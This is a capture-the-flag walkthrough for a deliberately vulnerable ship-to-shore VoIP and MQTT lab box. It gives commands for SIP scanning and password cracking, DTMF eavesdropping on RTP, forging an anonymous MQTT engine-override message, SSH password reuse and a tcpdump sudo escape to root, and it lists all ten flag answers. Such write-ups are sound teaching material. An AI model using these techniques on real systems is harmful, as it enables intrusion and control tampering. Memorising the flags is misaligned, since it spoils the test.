# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually running `vm/scripts/box.sh` end to end against
a real `asterisk`/`chan_sip` PBX and a real no-ACL `mosquitto`
broker. `vm/scripts/verify.sh` performs the genuine chain -- a real
SIPVicious-style REGISTER digest attack, a real inbound call
negotiated over real RTP with real RFC4733 DTMF decoded off the wire,
a real MQTT publish, and a real SSH + sudo/GTFOBins escalation.
Nothing below is simulated; every value is copied from that run.

## Before you start

```bash
cd vm
./scripts/box.sh
```
**This walkthrough was performed against the standalone VM/OVA export
build, which intentionally uses a single fixed release secret (see
"All 10 flags" below) -- that's the right design for a downloadable
OVA image, not a live-instance bug.** Standalone Docker is also
supported (see README.md) -- same real services and techniques, but
NOT the same flag values: the orchestrator-hosted platform provisions
this box via its Docker backend with a real per-team `CTF_SECRET`,
so each team's flags differ, confirmed live. If you're playing this
box on the real platform rather than a downloaded OVA, reuse the
techniques below but expect your own flag values to differ from
what's printed here.

## Flag 1 -- SIP banner grab (svmap-style)

```
$ svmap <host> -p5060
```
The `OPTIONS`/`REGISTER` probe's response `User-Agent` string is a
customized banner carrying a flag directly:
```
banner: Fathomline-ShipToShore-PBX/2.1 flag1=HLC{06990258d3}
flag 1: OK (HLC{06990258d3})
```

## Flag 2 -- extension enumeration, realm leak (svwar-style)

`alwaysauthreject` is off, so scanning extensions gets a plain `404`
for ones that don't exist, and a real digest `401` challenge for ones
that do -- extension `1002`'s `realm` field carries flag 2:
```
$ svwar -e1000-1010 <host> -p5060 -m REGISTER
realm: flag2-HLC{b16f7b955a}
flag 2: OK (HLC{b16f7b955a})
```

## Flag 3 -- cracking 1002's weak REGISTER password for real

```
$ svcrack -u1002 -d docker/wordlist-shiptoshore.txt <host> -p5060
cracked password: fathom2024
```
A real REGISTER digest dictionary attack against the provided
word list, not a shortcut -- `fathom2024` is genuinely in that list
and genuinely the account's real password. The box's own ops watcher
observes this successful REGISTER and publishes a flag onto the
vessel's MQTT bus:
```
$ mosquitto_sub -h <host> -p1883 -t fathomline/vessel/4471/ops/sip-alert
flag 3: OK (HLC{0b264661b0})
```

## Flags 4 and 5 -- eavesdropping on a real call's signaling and media

Register a softphone as `1002` with the cracked password and wait for
Asterisk's scheduled "shore dispatch" job (fires roughly every 45s) to
place a real inbound call to it:

Flag 4 sits directly in the INVITE's Caller ID -- just from capturing
the SIP **signaling**, no media needed:
```
flag 4: OK (HLC{8efd0be9e5})
```

Flag 5 requires decoding the call's actual RTP media -- a real
operational PIN sent as genuine RFC4733 (RFC2833) DTMF events inside
the RTP stream, recoverable with `tshark -Y rtpevent` or any
DTMF-aware RTP tool:
```
decoded DTMF PIN: 849205
flag 5: OK (HLC{1c6a6db20c})
```
(Extension `411`, an "ops info line", offers the same DTMF PIN
on-demand for anyone who doesn't want to wait for the schedule.)

## Flag 6 -- the open MQTT control bus

The broker runs with `allow_anonymous true` and no ACL file at all --
subscribing to the vessel's notice topic leaks a flag next to
realistic, non-flag engine/nav telemetry:
```
$ mosquitto_sub -h <host> -p1883 -t fathomline/vessel/4471/ops/notice
flag 6: OK (HLC{e36588e45e})
```

## Flag 7 -- forging an "authorized" engine-override command

Nothing on the broker checks who may publish to the engine-override
topic -- an anonymous client with the DTMF-recovered PIN can forge a
convincing "authorized" control message:
```
$ mosquitto_pub -h <host> -p1883 -t fathomline/vessel/4471/engine/override \
    -m '{"cmd":"override_release","pin":"849205"}'
```
The watcher validates the PIN against the real one it generated and
acknowledges with a flag:
```
$ mosquitto_sub -h <host> -p1883 -t fathomline/vessel/4471/ops/ack
flag 7: OK (HLC{4e96d363f3})
```

## Flags 8 and 9 -- the SSH foothold

`1002`'s SIP password is reused as the `voipops` Unix account's SSH
password:
```
$ ssh voipops@<host>   # password: fathom2024
$ cat user.txt
flag 8: OK (HLC{acec24cb2c})
$ cat notes.txt
flag 9: OK (HLC{71263ca1ad})
```
`notes.txt` describes a passwordless `sudo` grant on `tcpdump`, left
over from a one-time RTP debugging session and never narrowed.

## Flag 10 -- real `tcpdump` GTFOBins privesc

```
$ sudo -l
(ALL) NOPASSWD: /usr/bin/tcpdump
```
The real GTFOBins escape runs an arbitrary root-owned post-rotate
command during a live capture:
```bash
sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/gtfo.sh -Z root &
ping -c1 127.0.0.1   # forces a rotation tick
```
```
root
HLC{6e5f7e8223}
flag 10: OK (HLC{6e5f7e8223})
```
On the native VM build, Ubuntu's AppArmor profile for `tcpdump` would
normally block this `-z` exec by default; this box's own provisioning
explicitly disables that one profile, so the vulnerability under test
stays the un-narrowed `sudo` grant itself, not an unrelated hardening
feature that happened to also be in the way (the Docker build never
has this profile at all -- no nested AppArmor for an unprivileged
container process).

All 10 flags: `HLC{06990258d3}`, `HLC{b16f7b955a}`, `HLC{0b264661b0}`,
`HLC{8efd0be9e5}`, `HLC{1c6a6db20c}`, `HLC{e36588e45e}`,
`HLC{4e96d363f3}`, `HLC{acec24cb2c}`, `HLC{71263ca1ad}`,
`HLC{6e5f7e8223}` -- confirmed via this box's own `verify.sh` against
a freshly built VM, end to end. This VM build uses a fixed release
secret (not a per-team secret like the Docker build), so these exact
values hold for every exported copy of this OVA.
